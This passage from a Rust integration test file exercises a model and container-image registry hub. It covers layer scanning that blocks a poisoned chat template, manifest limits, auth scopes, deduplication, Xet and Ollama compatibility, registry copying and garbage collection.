}

#[tokio::test(flavor = "multi_thread")]
async fn the_layer_scan_flag_reads_model_like_files_inside_layers() {
    let s = start_with(|o| {
        o.scan = ScanPolicy {
            image_layers: true,
            enabled: true,
            block_on: Some(Severity::High),
            mode: ScanMode::Inline,
        };
    })
    .await;
    let clean = synth_image(
        false,
        Compression::Gzip,
        "amd64",
        &[vec![("usr/bin/x", prng(5, 3000))]],
    );
    let r = s.push_image("lib/clean", "v1", &clean).await;
    assert_eq!(r.status(), 201);
    assert!(
        r.headers().get("x-llmman-hub-scan").is_none(),
        "layers were scanned"
    );
    let hex = &clean.layers[0].digest()[7..].to_string();
    assert_eq!(s.hub.scanner.lookup(hex).len(), 1);
    for comp in [Compression::Gzip, Compression::Zstd, Compression::None] {
        let bad = synth_image(
            false,
            comp,
            "amd64",
            &[vec![(
                "usr/share/chat_template.jinja",
                POISONED.as_bytes().to_vec(),
            )]],
        );
        let r = s.push_image("lib/bad", "v1", &bad).await;
        assert_eq!(r.status(), 403, "{comp:?}: {}", r.text().await.unwrap());
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_foreign_layer_may_be_named_without_being_stored() {
    let s = start().await;
    let mut img = synth_image(true, Compression::Gzip, "amd64", &two_layers(7));
    let foreign = common::Blob {
        media_type: "application/vnd.docker.image.rootfs.foreign.diff.tar.gzip".into(),
        bytes: prng(99, 5000),
    };
    for b in std::iter::once(&img.config).chain(&img.layers) {
        s.push_blob("win/base", &b.bytes).await;
    }
    let mut m: Value = serde_json::from_slice(&img.manifest).unwrap();
    let mut d = foreign.descriptor();
    d["urls"] = json!(["https://example.invalid/layer"]);
    m["layers"].as_array_mut().unwrap().insert(0, d);
    img.manifest = serde_json::to_vec(&m).unwrap();
    let r = s
        .push_manifest_typed("win/base", "v1", &img.manifest, &img.manifest_type)
        .await;
    assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
    let (st, _, _) = s
        .get_bytes(&format!("/v2/win/base/blobs/{}", foreign.digest()))
        .await;
    assert_eq!(st, 404, "the registry does not hold it");
    // an ordinary missing layer is still refused
    let mut m2 = m.clone();
    m2["layers"][0]["mediaType"] = json!("application/vnd.docker.image.rootfs.diff.tar.gzip");
    let r = s
        .push_manifest_typed(
            "win/base",
            "v2",
            &serde_json::to_vec(&m2).unwrap(),
            &img.manifest_type,
        )
        .await;
    assert_eq!(r.status(), 404);
}

impl Srv {
    async fn push_manifest_typed(
        &self,
        repo: &str,
        reference: &str,
        body: &[u8],
        mt: &str,
    ) -> reqwest::Response {
        self.c
            .put(self.url(&format!("/v2/{repo}/manifests/{reference}")))
            .header("content-type", mt)
            .body(body.to_vec())
            .send()
            .await
            .unwrap()
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn an_image_with_hundreds_of_layers_and_a_manifest_at_the_limit_push_and_pull() {
    let s = start().await;
    let layers: Vec<Vec<(&str, Vec<u8>)>> = (0..300u64).map(|i| vec![("f", prng(i, 64))]).collect();
    let img = synth_image(false, Compression::Gzip, "amd64", &layers);
    let r = s.push_image("lib/many", "v1", &img).await;
    assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
    let (st, _, body) = s.get_bytes("/v2/lib/many/manifests/v1").await;
    assert_eq!((st, body.len()), (200, img.manifest.len()));
    // a manifest of exactly the 4 MiB limit is accepted, one byte more is SIZE_INVALID
    let mut m: Value = serde_json::from_slice(&img.manifest).unwrap();
    let mut pad = |n: usize| {
        m["annotations"] = json!({ "pad": "x".repeat(n) });
        serde_json::to_vec(&m).unwrap()
    };
    let base = pad(0).len();
    let exact = pad((4 << 20) - base);
    assert_eq!(exact.len(), 4 << 20);
    let r = s
        .push_manifest_typed("lib/many", "limit", &exact, &img.manifest_type)
        .await;
    assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
    let over = pad((4 << 20) - base + 1);
    assert_eq!(over.len(), (4 << 20) + 1);
    let r = s
        .push_manifest_typed("lib/many", "over", &over, &img.manifest_type)
        .await;
    assert_eq!(r.status(), 413);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "SIZE_INVALID"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn the_hugging_face_view_leaves_container_images_out_and_says_why() {
    let s = start().await;
    let img = synth_image(false, Compression::Gzip, "amd64", &two_layers(11));
    assert_eq!(s.push_image("acme/imgonly", "v1", &img).await.status(), 201);
    s.push_model("acme/model", "main", &[("config.json", b"{}".to_vec())])
        .await;
    // an image shares a repository with a model: the image tag is not a revision
    assert_eq!(s.push_image("acme/model", "v9", &img).await.status(), 201);
    let list: Value =
        s.c.get(s.url("/api/models"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let ids: Vec<&str> = list
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec!["acme/model"], "{list}");
    let r =
        s.c.get(s.url("/api/models/acme/imgonly"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    let v: Value = r.json().await.unwrap();
    assert!(
        v["error"].as_str().unwrap().contains("container images"),
        "{v}"
    );
    let r =
        s.c.get(s.url("/api/models/acme/imgonly/revision/v1"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    let refs: Value =
        s.c.get(s.url("/api/models/acme/model/refs"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let names: Vec<&str> = refs["branches"]
        .as_array()
        .unwrap()
        .iter()
        .map(|b| b["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["main"], "{refs}");
    // the OCI side still lists both
    let cat: Value =
        s.c.get(s.url("/v2/_catalog"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(cat["repositories"].as_array().unwrap().len(), 2);
}

#[tokio::test(flavor = "multi_thread")]
async fn identical_layers_in_other_repositories_and_mounts_cost_no_extra_blobs() {
    let s = start().await;
    let img = synth_image(false, Compression::Gzip, "amd64", &two_layers(21));
    s.push_image("one/a", "v1", &img).await;
    let before = s.hub.store.usage();
    // the same bytes uploaded again to another repository
    assert_eq!(s.push_image("two/b", "v1", &img).await.status(), 201);
    // and a cross-repository mount into a third
    let l0 = img.layers[0].digest();
    let r =
        s.c.post(s.url(&format!("/v2/three/c/blobs/uploads/?mount={l0}&from=one/a")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 201);
    let after = s.hub.store.usage();
    assert_eq!(before.files, after.files, "no blob was stored twice");
    assert_eq!(before.logical_bytes, after.logical_bytes);
    // a mount from a repository the caller cannot read is refused (an upload starts instead)
    let r =
        s.c.post(s.url(&format!(
            "/v2/three/c/blobs/uploads/?mount={}&from=nobody/x",
            img.layers[1].digest()
        )))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 202);
}

#[tokio::test(flavor = "multi_thread")]
async fn stats_separate_image_bytes_from_model_bytes() {
    let s = start().await;
    let img = synth_image(false, Compression::Gzip, "amd64", &two_layers(31));
    s.push_image("lib/app", "v1", &img).await;
    s.push_model(
        "acme/m",
        "v1",
        &[("model.safetensors", safetensors(4, 6000))],
    )
    .await;
    let v = llmman::hub::maint::stats(&s.hub);
    let want: u64 = std::iter::once(&img.config)
        .chain(&img.layers)
        .map(|b| b.bytes.len() as u64)
        .sum::<u64>()
        + img.manifest.len() as u64;
    assert_eq!(v["images"]["logical_bytes"].as_u64().unwrap(), want, "{v}");
    assert_eq!(v["images"]["repositories"], 1);
    assert_eq!(v["images"]["tags"], 1);
    assert!(v["models"]["logical_bytes"].as_u64().unwrap() > 6000);
    assert_eq!(v["per_repo"]["lib/app"]["kind"], "image");
    assert_eq!(v["per_repo"]["acme/m"]["kind"], "model");
}

#[tokio::test(flavor = "multi_thread")]
async fn auth_scopes_and_anonymous_pull_apply_to_images_like_models() {
    let s = start_with(|o| {
        o.auth_toml = Some(TOKENS.into());
        o.anonymous_pull = true;
    })
    .await;
    let img = synth_image(true, Compression::Gzip, "amd64", &two_layers(41));
    let push = |tok: Option<&str>, repo: &str| {
        let (s, img) = (&s, &img);
        let tok = tok.map(str::to_string);
        let repo = repo.to_string();
        async move {
            let mut last = 0;
            for b in std::iter::once(&img.config).chain(&img.layers) {
                let mut rq =
                    s.c.post(s.url(&format!("/v2/{repo}/blobs/uploads/?digest={}", b.digest())));
                if let Some(t) = &tok {
                    rq = rq.bearer_auth(t);
                }
                last = rq
                    .body(b.bytes.clone())
                    .send()
                    .await
                    .unwrap()
                    .status()
                    .as_u16();
                if last != 201 {
                    return last;
                }
            }
            last
        }
    };
    assert_eq!(push(None, "acme/img").await, 401);
    assert_eq!(push(Some("reader-secret"), "acme/img").await, 403);
    assert_eq!(push(Some("hf_writer_secret"), "other/img").await, 403);
    assert_eq!(push(Some("hf_writer_secret"), "acme/img").await, 201);
    let r =
        s.c.put(s.url("/v2/acme/img/manifests/v1"))
            .bearer_auth("hf_writer_secret")
            .header("content-type", &img.manifest_type)
            .body(img.manifest.clone())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 201);
    assert_eq!(
        s.get_bytes("/v2/acme/img/manifests/v1").await.0,
        200,
        "anonymous pull"
    );
    let r =
        s.c.put(s.url("/v2/acme/img/manifests/v2"))
            .header("content-type", &img.manifest_type)
            .body(img.manifest.clone())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 401, "anonymous push is refused");
}

#[tokio::test(flavor = "multi_thread")]
async fn images_get_the_hubs_signature_like_models() {
    let s = start_with(|o| o.sign_auto = true).await;
    let img = synth_image(false, Compression::Gzip, "amd64", &two_layers(51));
    assert_eq!(s.push_image("lib/signed", "v1", &img).await.status(), 201);
    let tag = format!("sha256-{}.sig", &img.digest()[7..]);
    let (st, _, body) = s
        .get_bytes(&format!("/v2/lib/signed/manifests/{tag}"))
        .await;
    assert_eq!(st, 200, "{}", String::from_utf8_lossy(&body));
    let sigs = s.hub.signatures("lib/signed", &img.digest(), "h");
    assert!(!sigs.is_empty());
}

// ---- Xet uploads, ollama ---------------------------------------------------------------

#[tokio::test(flavor = "multi_thread")]
async fn the_xet_token_request_is_answered_in_the_shape_hf_xet_reads() {
    let s = start().await;
    s.push_model("x/m", "main", &[("a.txt", b"x".to_vec())])
        .await;
    let r =
        s.c.get(s.url("/api/models/x/m/xet-write-token/main"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let cas = r.headers()["x-xet-cas-url"].to_str().unwrap().to_string();
    let prefix = cas.strip_prefix(&s.base).unwrap().to_string();
    assert!(
        prefix.starts_with("/xet-cas/") && prefix.len() > "/xet-cas/".len(),
        "{cas}"
    );
    let tok = r.headers()["x-xet-access-token"]
        .to_str()
        .unwrap()
        .to_string();
    assert!(r.headers().contains_key("x-xet-token-expiration"));
    let v: Value = r.json().await.unwrap();
    assert_eq!(
        (v["casUrl"].as_str(), v["accessToken"].as_str()),
        (Some(cas.as_str()), Some(tok.as_str()))
    );
    assert!(v["exp"].as_u64().unwrap() > 1_700_000_000);
    // the staging server needs that token, and does not offer global dedup or presigned xorb uploads
    let call = |method: reqwest::Method, path: &str, auth: Option<&str>| {
        let mut rq = s.c.request(method, s.url(path));
        if let Some(a) = auth {
            rq = rq.bearer_auth(a);
        }
        rq.send()
    };
    assert_eq!(
        call(reqwest::Method::POST, &format!("{prefix}/v1/shards"), None)
            .await
            .unwrap()
            .status(),
        401
    );
    assert_eq!(
        call(
            reqwest::Method::POST,
            &format!("{prefix}/v1/shards"),
            Some("1:x:x/m")
        )
        .await
        .unwrap()
        .status(),
        401
    );
    let hash = "a".repeat(64);
    for (m, p) in [
        (
            reqwest::Method::GET,
            format!("{prefix}/v1/chunks/default/{hash}"),
        ),
        (
            reqwest::Method::POST,
            format!("{prefix}/v1/xorb-grants/default/{hash}"),
        ),
        (
            reqwest::Method::GET,
            format!("{prefix}/v1/reconstructions/{hash}"),
        ),
        (reqwest::Method::GET, format!("{prefix}/simulation/ping")),
    ] {
        assert_eq!(
            call(m.clone(), &p, Some(&tok)).await.unwrap().status(),
            404,
            "{m} {p}"
        );
    }
    // a read-only token holder cannot ask for a write token
    let r =
        s.c.get(s.url("/api/models/nobody/here/xet-write-token/main"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_file_uploaded_with_the_real_xet_client_is_stored_as_the_blob_a_commit_names() {
    use xet::xet_session::{HeaderMap, Sha256Policy, XetSessionBuilder};
    let s = start().await;
    s.push_model("x/m", "main", &[("a.txt", b"x".to_vec())])
        .await;
    let data = prng(77, 9_000_000);
    let oid = sha(&data);
    let refresh = format!("{}/api/models/x/m/xet-write-token/main", s.base);
    let session = XetSessionBuilder::new().build().unwrap();
    let commit = session
        .new_upload_commit()
        .unwrap()
        .with_token_refresh_url(refresh, HeaderMap::new())
        .build()
        .await
        .unwrap();
    commit
        .upload_bytes(data.clone(), Sha256Policy::Compute, Some("w.dat".into()))
        .await
        .unwrap();
    let report = commit.commit().await.unwrap();
    let meta_sha = report
        .uploads
        .values()
        .next()
        .unwrap()
        .xet_info
        .sha256()
        .map(str::to_string);
    assert_eq!(
        meta_sha.as_deref(),
        Some(oid.as_str()),
        "the client names the file by its SHA-256"
    );
    assert!(
        s.hub.store.blob_size(&oid).is_none(),
        "nothing is a blob until a commit names it"
    );
    // the commit of a file nobody uploaded is refused; the one naming the upload stores it
    let commit = |oid: &str, size: usize| {
        let line = |v: Value| serde_json::to_string(&v).unwrap();
        let body = [
            line(json!({ "key": "header", "value": { "summary": "xet" } })),
            line(json!({ "key": "lfsFile", "value": { "path": "w/w.dat", "algo": "sha256", "oid": oid, "size": size } })),
        ]
        .join("\n");
        s.c.post(s.url("/api/models/x/m/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(body)
            .send()
    };
    assert_eq!(commit(&sha(b"other"), 5).await.unwrap().status(), 400);
    let r = commit(&oid, data.len()).await.unwrap();
    assert_eq!(r.status(), 200, "{}", r.text().await.unwrap());
    let (st, _, body) = s.get_bytes("/x/m/resolve/main/w/w.dat").await;
    assert_eq!(st, 200);
    assert_eq!(
        body, data,
        "the file is served over plain HTTP, byte for byte"
    );
    assert!(
        std::fs::read_dir(s.dir.path().join("hub/xet")).is_ok(),
        "the staging area exists"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn ollama_gets_a_gguf_manifest_and_its_blob_from_a_second_origin() {
    let s = start().await;
    let gguf = common::gguf(&[("general.architecture", "llama")], &prng(5, 2048));
    let other_quant = common::gguf(&[("general.architecture", "llama")], &prng(6, 2048));
    let files = [
        ("tiny-PQ4_0.gguf", other_quant),
        ("tiny-Q4_0.gguf", gguf.clone()),
    ];
    s.push_model("acme/tiny", "main", &files).await;
    let (st, h, body) = s.get_bytes("/v2/acme/tiny/manifests/Q4_0").await;
    assert_eq!(st, 200);
    assert!(h["content-type"]
        .to_str()
        .unwrap()
        .contains("docker.distribution.manifest.v2"));
    assert_eq!(
        sha(&body),
        "6e44bdb8fa6934f3c9fb2fd278ad999fb026fec5c542a33ffdf37728d1a9860b",
        "a client that has it finds it unchanged"
    );
    let m: Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(
        m["layers"][0]["mediaType"],
        "application/vnd.ollama.image.model"
    );
    let digest = m["layers"][0]["digest"].as_str().unwrap().to_string();
    let port = s.base.rsplit(':').next().unwrap().to_string();
    let c = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();
    let get = |host: String, ua: &'static str, method: reqwest::Method| {
        let rq = c
            .request(method, s.url(&format!("/v2/acme/tiny/blobs/{digest}")))
            .header("host", host)
            .header("user-agent", ua);
        async move { rq.send().await.unwrap() }
    };
    let own = format!("127.0.0.1:{port}");
    let other = format!("[::ffff:127.0.0.1]:{port}");
    let r = get(own.clone(), "ollama-transfer/1.0", reqwest::Method::GET).await;
    assert_eq!(r.status(), 307);
    assert_eq!(
        r.headers()["location"],
        format!("http://{other}/v2/acme/tiny/blobs/{digest}").as_str()
    );
    let r = get(
        other,
        "ollama/0.40 (amd64 linux) Go/1.26",
        reqwest::Method::GET,
    )
    .await;
    assert_eq!(r.status(), 200, "the second spelling is served directly");
    assert_eq!(r.bytes().await.unwrap().as_ref(), gguf.as_slice());
    assert_eq!(
        get(own.clone(), "ollama/0.40", reqwest::Method::HEAD)
            .await
            .status(),
        200,
        "a HEAD is answered"
    );
    assert_eq!(
        get(own, "curl/8", reqwest::Method::GET).await.status(),
        200,
        "other clients are never redirected"
    );
}

// ---- hub copy ----------------------------------------------------------------------------

fn copy_opts(preserve: bool, scratch: &Path) -> llmman::hub::copy::CopyOpts {
    llmman::hub::copy::CopyOpts {
        client: llmman::hub::client::ClientOpts {
            concurrency: 4,
            ..Default::default()
        },
        preserve_digests: preserve,
        scratch: Some(scratch.to_path_buf()),
        ..Default::default()
    }
}

fn gunzip(b: &[u8]) -> Vec<u8> {
    use std::io::Read;
    let mut out = Vec::new();
    flate2::read::GzDecoder::new(b)
        .read_to_end(&mut out)
        .unwrap();
    out
}

#[tokio::test(flavor = "multi_thread")]
async fn copy_stores_every_platform_uncompressed_or_byte_for_byte() {
    let src = start().await;
    let dst = start().await;
    let amd = synth_image(true, Compression::Gzip, "amd64", &two_layers(61));
    let arm = synth_image(true, Compression::Gzip, "arm64", &two_layers(62));
    for img in [&amd, &arm] {
        assert_eq!(
            src.push_image("lib/app", &img.digest(), img).await.status(),
            201
        );
    }
    let (idx, mt) = synth_index(true, &[&amd, &arm]);
    let r = src.push_manifest_typed("lib/app", "v1", &idx, &mt).await;
    assert_eq!(r.status(), 201);
    let from = format!("{}/lib/app:v1", src.base.trim_start_matches("http://"));
    let to = |n: &str| format!("{}/copy/{n}:v1", dst.base.trim_start_matches("http://"));
    let scratch = tempfile::tempdir().unwrap();

    let rep = llmman::hub::copy::copy(&from, &to("plain"), &copy_opts(false, scratch.path()))
        .await
        .unwrap();
    assert_eq!(rep.manifests, 3, "two platforms and the list");
    assert_eq!(rep.layers_copied, 4);
    let (st, h, body) = dst.get_bytes("/v2/copy/plain/manifests/v1").await;
    assert_eq!(st, 200);
    assert_eq!(h["content-type"], "application/vnd.oci.image.index.v1+json");
    let top: Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(top["manifests"].as_array().unwrap().len(), 2);
    let child = top["manifests"][0]["digest"].as_str().unwrap();
    let (_, _, cb) = dst
        .get_bytes(&format!("/v2/copy/plain/manifests/{child}"))
        .await;
    let m: Value = serde_json::from_slice(&cb).unwrap();
    assert_eq!(
        m["layers"][0]["mediaType"],
        "application/vnd.oci.image.layer.v1.tar"
    );
    assert_eq!(
        m["config"]["mediaType"],
        "application/vnd.oci.image.config.v1+json"
    );
    let want = gunzip(&amd.layers[0].bytes);
    assert_eq!(
        m["layers"][0]["digest"],
        format!("sha256:{}", sha(&want)).as_str()
    );
    let (st, _, got) = dst
        .get_bytes(&format!(
            "/v2/copy/plain/blobs/{}",
            m["layers"][0]["digest"].as_str().unwrap()
        ))
        .await;
    assert_eq!((st, got), (200, want), "the layer is the uncompressed tar");
    // the same copy again moves no layer
    let again = llmman::hub::copy::copy(&from, &to("plain"), &copy_opts(false, scratch.path()))
        .await
        .unwrap();
    assert_eq!((again.layers_copied, again.layers_present), (0, 4));

    let rep = llmman::hub::copy::copy(&from, &to("kept"), &copy_opts(true, scratch.path()))
        .await
        .unwrap();
    assert_eq!(rep.manifests, 3);
    let (st, _, body) = dst.get_bytes("/v2/copy/kept/manifests/v1").await;
    assert_eq!(
        (st, body),
        (200, idx.clone()),
        "the manifest list is byte-identical"
    );
    for img in [&amd, &arm] {
        let (st, _, b) = dst
            .get_bytes(&format!("/v2/copy/kept/manifests/{}", img.digest()))
            .await;
        assert_eq!((st, b), (200, img.manifest.clone()));
        let (st, _, b) = dst
            .get_bytes(&format!("/v2/copy/kept/blobs/{}", img.layers[1].digest()))
            .await;
        assert_eq!(
            (st, b),
            (200, img.layers[1].bytes.clone()),
            "layers keep their compression"
        );
    }
    // a destination with no tag takes the source's
    let bare = format!("{}/copy/bare", dst.base.trim_start_matches("http://"));
    llmman::hub::copy::copy(&from, &bare, &copy_opts(false, scratch.path()))
        .await
        .unwrap();
    assert_eq!(dst.get_bytes("/v2/copy/bare/manifests/v1").await.0, 200);
}

#[tokio::test(flavor = "multi_thread")]
async fn copying_a_new_version_sends_only_the_chunks_the_hub_lacks() {
    let src = start().await;
    let dst = start().await;
    let base = prng(90, 3_000_000);
    let mut edited = base.clone();
    for b in &mut edited[1_500_000..1_500_064] {
        *b ^= 0x5A;
    }
    let v1 = synth_image(
        false,
        Compression::Gzip,
        "amd64",
        &[
            vec![("data/blob.bin", base)],
            vec![("etc/x", b"1".to_vec())],
        ],
    );
    let v2 = synth_image(
        false,
        Compression::Gzip,
        "amd64",
        &[
            vec![("data/blob.bin", edited)],
            vec![("etc/x", b"1".to_vec())],
        ],
    );
    src.push_image("lib/big", "v1", &v1).await;
    src.push_image("lib/big", "v2", &v2).await;
    let host = |h: &Srv| h.base.trim_start_matches("http://").to_string();
    let scratch = tempfile::tempdir().unwrap();
    let o = copy_opts(false, scratch.path());
    let a = llmman::hub::copy::copy(
        &format!("{}/lib/big:v1", host(&src)),
        &format!("{}/c/big:v1", host(&dst)),
        &o,
    )
    .await
    .unwrap();
    assert!(a.transfer.used_hub_protocol);
    assert!(
        a.transfer.bytes_transferred > 2_900_000,
        "{}",
        a.transfer.bytes_transferred
    );
    let b = llmman::hub::copy::copy(
        &format!("{}/lib/big:v2", host(&src)),
        &format!("{}/c/big:v2", host(&dst)),
        &o,
    )
    .await
    .unwrap();
    assert_eq!(b.layers_present, 1, "the unchanged layer is already there");
    assert!(
        b.transfer.bytes_transferred < 300_000,
        "the second version sent {} bytes of a 3 MB layer",
        b.transfer.bytes_transferred
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn hub_push_and_pull_carry_a_container_image_through_the_chunk_protocol() {
    let s = start().await;
    let img = synth_image(
        false,
        Compression::None,
        "amd64",
        &[
            vec![("data", prng(41, 2_000_000))],
            vec![("f", b"1".to_vec())],
        ],
    );
    let reference = format!("{}/lib/img:v1", s.base.trim_start_matches("http://"));
    let local = tempfile::tempdir().unwrap();
    img.store_in(
        &llmman::storage::OciStore::open(local.path()).unwrap(),
        &reference,
    );
    let opts = llmman::hub::client::ClientOpts {
        concurrency: 4,
        ..Default::default()
    };
    let rep = llmman::hub::client::push(local.path(), &reference, &opts)
        .await
        .unwrap();
    assert!(rep.used_hub_protocol);
    let (st, _, m) = s.get_bytes("/v2/lib/img/manifests/v1").await;
    assert_eq!((st, m), (200, img.manifest.clone()));
    assert_eq!(
        s.hub.kind_of_digest(&img.digest()),
        llmman::hub::image::Kind::Image
    );
    let dest = tempfile::tempdir().unwrap();
    llmman::hub::client::pull(dest.path(), &reference, &opts)
        .await
        .unwrap();
    assert_eq!(
        std::fs::read(
            dest.path()
                .join("blobs/sha256")
                .join(&img.layers[0].digest()[7..])
        )
        .unwrap(),
        img.layers[0].bytes
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn gc_keeps_the_layers_a_remaining_image_shares_and_removes_the_rest() {
    let s = start().await;
    let shared = vec![("shared/lib", prng(71, 50_000))];
    let a = synth_image(
        false,
        Compression::Gzip,
        "amd64",
        &[shared.clone(), vec![("a", prng(72, 40_000))]],
    );
    let b = synth_image(
        false,
        Compression::Gzip,
        "amd64",
        &[shared, vec![("b", prng(73, 40_000))]],
    );
    s.push_image("lib/gc", "a", &a).await;
    s.push_image("lib/gc", "b", &b).await;
    assert_eq!(a.layers[0].digest(), b.layers[0].digest());
    let r =
        s.c.delete(s.url("/v2/lib/gc/manifests/a"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    let h = s.hub.clone();
    let rep = tokio::task::spawn_blocking(move || {
        llmman::hub::maint::gc(&h, std::time::Duration::ZERO, true, false)
    })
    .await
    .unwrap()
    .unwrap();
    assert!(rep.blobs_removed >= 2, "{rep:?}");
    assert!(
        s.hub.store.has_blob(&a.layers[0].digest()[7..]),
        "still used by b"
    );
    assert!(
        !s.hub.store.has_blob(&a.layers[1].digest()[7..]),
        "only a used it"
    );
    assert_eq!(s.get_bytes("/v2/lib/gc/manifests/b").await.0, 200);
    assert_eq!(
        s.get_bytes(&format!("/v2/lib/gc/blobs/{}", b.layers[1].digest()))
            .await
            .0,
        200
    );
}

/// Deletions request a background GC with the normal grace window: old unreferenced blobs go,
/// blobs another repository still holds stay, and fresh blobs are protected by the grace period.
#[tokio::test(flavor = "multi_thread")]
async fn deleting_a_repository_reclaims_its_old_unreferenced_blobs_in_the_background() {
    let s = start().await;
    let shared = b"shared layer".to_vec();
    let (dropped_manifest, dropped) = s
        .push_model(
            "o/drop",
            "v1",
            &[
                ("shared.bin", shared.clone()),
                ("only-drop.bin", b"only this repo".to_vec()),
            ],
        )
        .await;
    let (kept_manifest, kept) = s
        .push_model("o/keep", "v1", &[("shared.bin", shared)])
        .await;
    let digest = |v: &Value| v["digest"].as_str().unwrap().to_string();
    let old = |digest: &str| {
        let path = s
            .dir
            .path()
            .join("blobs/sha256")
            .join(digest.trim_start_matches("sha256:"));
        let at = std::time::SystemTime::now() - std::time::Duration::from_secs(7200);
        llmman::fsutil::set_mtime(&path, at).unwrap();
    };
    for (manifest_digest, model) in [(&dropped_manifest, &dropped), (&kept_manifest, &kept)] {
        old(manifest_digest);
        old(&digest(&model["config"]));
        for layer in model["layers"].as_array().unwrap() {
            old(&digest(layer));
        }
    }
    let unique = digest(&dropped["layers"][1]);
    let shared_digest = digest(&dropped["layers"][0]);
    let kept_only = digest(&kept["layers"][0]);

    let r =
        s.c.delete(s.url("/api/repos/delete"))
            .json(&json!({ "name": "drop", "organization": "o", "type": "model" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);

    // The background sweep runs without another `hub gc` call.
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    while s.hub.store.has_blob(unique.trim_start_matches("sha256:")) {
        assert!(
            std::time::Instant::now() < deadline,
            "the unique layer was not reclaimed"
        );
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    assert!(!s
        .hub
        .store
        .has_blob(dropped_manifest.trim_start_matches("sha256:")));
    assert!(s
        .hub
        .store
        .has_blob(shared_digest.trim_start_matches("sha256:")));
    assert!(s
        .hub
        .store
        .has_blob(kept_only.trim_start_matches("sha256:")));
    assert!(s
        .hub
        .store
        .has_blob(kept_manifest.trim_start_matches("sha256:")));
}

/// Deleting a manifest by digest also starts the background sweep.
#[tokio::test(flavor = "multi_thread")]
async fn deleting_a_manifest_by_digest_reclaims_its_old_unreferenced_blobs() {
    let s = start().await;
    let (manifest_digest, model) = s
        .push_model("o/dig", "v1", &[("only.bin", b"manifest delete".to_vec())])
        .await;
    let layer = model["layers"][0]["digest"].as_str().unwrap().to_string();
    for digest in [
        manifest_digest.as_str(),
        model["config"]["digest"].as_str().unwrap(),
        layer.as_str(),
    ] {
        let path = s
            .dir
            .path()
            .join("blobs/sha256")
            .join(digest.trim_start_matches("sha256:"));
        let at = std::time::SystemTime::now() - std::time::Duration::from_secs(7200);
        llmman::fsutil::set_mtime(&path, at).unwrap();
    }
    let r =
        s.c.delete(s.url(&format!("/v2/o/dig/manifests/{manifest_digest}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    while s.hub.store.has_blob(layer.trim_start_matches("sha256:")) {
        assert!(
            std::time::Instant::now() < deadline,
            "the layer was not reclaimed"
        );
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    assert!(!s
        .hub
        .store
        .has_blob(manifest_digest.trim_start_matches("sha256:")));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_large_layer_is_fetched_as_parallel_ranges_and_arrives_byte_exact() {
    let src = start().await;
    let dst = start().await;
    let img = synth_image(
        false,
        Compression::None,
        "amd64",
        &[vec![("big", prng(81, 40 << 20))]],
    );
    src.push_image("lib/big", "v1", &img).await;
    let host = |h: &Srv| h.base.trim_start_matches("http://").to_string();
    let scratch = tempfile::tempdir().unwrap();
    let mut o = copy_opts(true, scratch.path());
    o.parallel_ranges = 4;
    let before = src
        .hub
        .store
        .counters
        .bytes_served
        .load(std::sync::atomic::Ordering::Relaxed);
    let rep = llmman::hub::copy::copy(
        &format!("{}/lib/big:v1", host(&src)),
        &format!("{}/c/big:v1", host(&dst)),
        &o,
    )
    .await
    .unwrap();
    assert_eq!(rep.layers_copied, 1);
    let served = src
        .hub
        .store
        .counters
        .bytes_served
        .load(std::sync::atomic::Ordering::Relaxed)
        - before;
    let once = (img.layers[0].bytes.len() + img.config.bytes.len()) as u64;
    assert_eq!(
        served, once,
        "four ranges together are the layer once, and the config is read once"
    );
    let (st, _, got) = dst
        .get_bytes(&format!("/v2/c/big/blobs/{}", img.layers[0].digest()))
        .await;
    assert_eq!((st, got), (200, img.layers[0].bytes.clone()));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_interrupted_layer_download_continues_with_a_range_request() {
    let src = start().await;
    let dst = start().await;
    let img = synth_image(
        false,
        Compression::None,
        "amd64",
        &[vec![("big", prng(82, 3 << 20))]],
    );
    src.push_image("lib/big", "v1", &img).await;
    let layer = &img.layers[0];
    let scratch = tempfile::tempdir().unwrap();
    let have = 1_000_000usize;
    std::fs::write(
        scratch
            .path()
            .join(format!("{}.part", &layer.digest()[7..])),
        &layer.bytes[..have],
    )
    .unwrap();
    let host = |h: &Srv| h.base.trim_start_matches("http://").to_string();
    let before = src
        .hub
        .store
        .counters
        .bytes_served
        .load(std::sync::atomic::Ordering::Relaxed);
    let o = copy_opts(true, scratch.path());
    llmman::hub::copy::copy(
